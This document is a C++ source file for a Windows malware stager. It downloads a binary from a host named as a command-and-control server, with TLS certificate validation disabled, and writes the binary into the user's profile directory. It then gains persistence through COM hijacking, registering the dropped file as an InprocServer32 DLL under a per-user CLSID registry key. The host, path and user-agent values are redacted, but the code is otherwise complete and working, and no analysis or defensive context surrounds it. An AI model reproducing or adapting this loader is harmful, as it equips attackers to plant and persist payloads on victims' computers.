#include <windows.h>
#include <lmcons.h>
#include <winhttp.h>
#pragma comment(lib, "winhttp.lib")

struct Shellcode {
    byte* data;
    DWORD len;
};

size_t custom_strlen(const char* str) {
    size_t len = 0;
    while (str[len]) len++;
    return len;
}

Shellcode Download(LPCWSTR host, INTERNET_PORT port) {
    struct Shellcode out = { nullptr, 0 };
    HINTERNET hSession = NULL, hConnect = NULL, hRequest = NULL;

    hSession = WinHttpOpen(L"redacted header identifier for C2 server", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);

    if (hSession)
        hConnect = WinHttpConnect(hSession, host, port, 0);

    if (hConnect)
        hRequest = WinHttpOpenRequest(hConnect, L"GET", L"/redactedBinaryFile", NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);

    if (hRequest) {
        DWORD dwFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA |
            SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
            SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        WinHttpSetOption(hRequest, WINHTTP_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
        if (WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0))
            if (WinHttpReceiveResponse(hRequest, NULL)) {

                DWORD dwContentLength = 0;
                DWORD dwSizeOfSize = sizeof(dwContentLength);
                if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_CONTENT_LENGTH | WINHTTP_QUERY_FLAG_NUMBER,
                    WINHTTP_HEADER_NAME_BY_INDEX, &dwContentLength, &dwSizeOfSize, WINHTTP_NO_HEADER_INDEX)) {

                    byte* payload = (byte*)malloc(dwContentLength);
                    if (payload) {
                        DWORD dwDownloaded = 0;
                        DWORD totalRead = 0;

                        while (totalRead < dwContentLength) {
                            if (!WinHttpReadData(hRequest, payload + totalRead, dwContentLength - totalRead, &dwDownloaded) || dwDownloaded == 0) {
                                break;
                            }
                            totalRead += dwDownloaded;
                        }
                        out.data = payload;
                        out.len = totalRead;
                    }
                }
            }
    }

    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);

    return out;
}

int WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nShowCmd) {
    HKEY hKey;
    char username[UNLEN + 1];
    DWORD username_len = UNLEN + 1;
    char fullPath[MAX_PATH];

    const char* prefix = "C:\\Users\\";
    const char* suffix = "redactedPath";

    if (!GetUserNameA(username, &username_len)) {
        return 1;
    }

    size_t prefixLen = custom_strlen(prefix);
    size_t userLen = custom_strlen(username);
    size_t suffixLen = custom_strlen(suffix);

    char* currentPos = fullPath;

    for (size_t i = 0; i < prefixLen; i++) *currentPos++ = prefix[i];
    for (size_t i = 0; i < userLen; i++) *currentPos++ = username[i];
    for (size_t i = 0; i < suffixLen; i++) *currentPos++ = suffix[i];

    *currentPos = '\0';

    Shellcode sc = Download(L"redactedIP", 443);

    if (sc.data != nullptr && sc.len > 0) {
        HANDLE hFile = CreateFileA(fullPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            DWORD dwWritten = 0;
            WriteFile(hFile, sc.data, sc.len, &dwWritten, NULL);
            CloseHandle(hFile);
        }
    }

    free(sc.data);

    const char* subKeyPath = "Software\\Classes\\CLSID\\{9FC8E510-A27C-4B3B-B9A3-BF65F00256A8}\\InprocServer32";
    const char* threadingModel = "both";

    if (RegCreateKeyExA(HKEY_CURRENT_USER, subKeyPath, 0, NULL, REG_OPTION_NON_VOLATILE,
        KEY_WRITE, NULL, &hKey, NULL) == ERROR_SUCCESS) {

        RegSetValueExA(hKey, "ThreadingModel", 0, REG_SZ,
            (const BYTE*)threadingModel, (DWORD)(custom_strlen(threadingModel) + 1));

        RegSetValueExA(hKey, NULL, 0, REG_SZ,
            (const BYTE*)fullPath, (DWORD)(custom_strlen(fullPath) + 1));

        RegCloseKey(hKey);
    }

    return 0;
}
